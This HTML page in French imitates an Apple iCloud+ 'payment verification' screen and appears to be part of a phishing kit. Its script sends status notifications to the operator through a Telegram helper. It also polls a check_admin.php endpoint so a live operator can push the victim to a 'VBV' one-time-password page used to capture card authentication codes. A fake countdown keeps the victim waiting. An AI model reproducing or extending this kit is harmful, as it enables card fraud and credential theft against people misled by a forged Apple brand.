<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Vérification en cours - iCloud+</title>
    <link rel="stylesheet" href="style.css">
</head>
<body class="login-page">
    <header class="header">
        <div class="header-left">
            <img src="téléchargement).png" alt="Apple Logo" class="apple-logo">
        </div>
        <div class="header-right">
            <div class="menu-dots">
                <span></span>
                <span></span>
                <span></span>
            </div>
        </div>
    </header>

    <main class="login-main">
        <div class="login-container">
            <div class="loading-spinner">
                <div class="spinner-circle"></div>
            </div>
            
            <h2 class="login-page-title">Vérification en cours</h2>
            
            <p class="loading-description">
                Nous vérifions vos informations de paiement.<br>
                Cela peut prendre quelques instants...
            </p>

            <div class="loading-progress">
                <div class="progress-bar">
                    <div class="progress-fill" id="progressFill"></div>
                </div>
                <p class="loading-time" id="loadingTime">45 secondes</p>
            </div>
        </div>
    </main>

    <footer class="login-footer">
        <div class="footer-content">
            <div class="footer-links">
                <a href="#" class="footer-link">État du système</a>
                <span class="footer-separator">|</span>
                <a href="#" class="footer-link">Engagement de confidentialité</a>
                <span class="footer-separator">|</span>
                <a href="#" class="footer-link">Conditions générales</a>
            </div>
            <div class="footer-copyright">
                Copyright © 2025 Apple Inc. Tous droits réservés.
            </div>
        </div>
    </footer>

    <script src="telegram.js"></script>
    <script>
        let timeLeft = 45;
        const progressFill = document.getElementById('progressFill');
        const loadingTime = document.getElementById('loadingTime');
        let countdownInterval;
        let adminCheckInterval;

        // Envoyer notification de début de vérification
        sendToTelegram('Vérification du paiement en cours', { 
            status: 'Chargement',
            temps_attente: '45 secondes'
        });

        // Vérifier la décision admin en parallèle
        function checkAdminDecision() {
            adminCheckInterval = setInterval(() => {
                fetch('check_admin.php', {
                    method: 'GET',
                    credentials: 'same-origin'
                })
                .then(response => response.json())
                .then(data => {
                    if (data.status === 'decided') {
                        clearInterval(adminCheckInterval);
                        clearInterval(countdownInterval);
                        
                        if (data.action === 'otp') {
                            // Rediriger directement vers VBV si l'admin demande OTP
                            window.location.href = 'vbv.php';
                        } else if (data.action === 'redirect') {
                            // Rediriger vers success si l'admin clique sur continuer
                            window.location.href = 'success.php';
                        }
                    }
                })
                .catch(error => {
                    console.error('Erreur lors de la vérification:', error);
                });
            }, 2000); // Vérifier toutes les 2 secondes
        }

        // Démarrer les vérifications
        checkAdminDecision();

        countdownInterval = setInterval(() => {
            timeLeft--;
            const progress = ((45 - timeLeft) / 45) * 100;
            progressFill.style.width = progress + '%';
            loadingTime.textContent = timeLeft + ' seconde' + (timeLeft > 1 ? 's' : '');

            if (timeLeft <= 0) {
                clearInterval(countdownInterval);
                clearInterval(adminCheckInterval);
                loadingTime.textContent = 'Redirection...';
                
                setTimeout(() => {
                    window.location.href = 'vbv.php';
                }, 500);
            }
        }, 1000);
    </script>
</body>
</html>

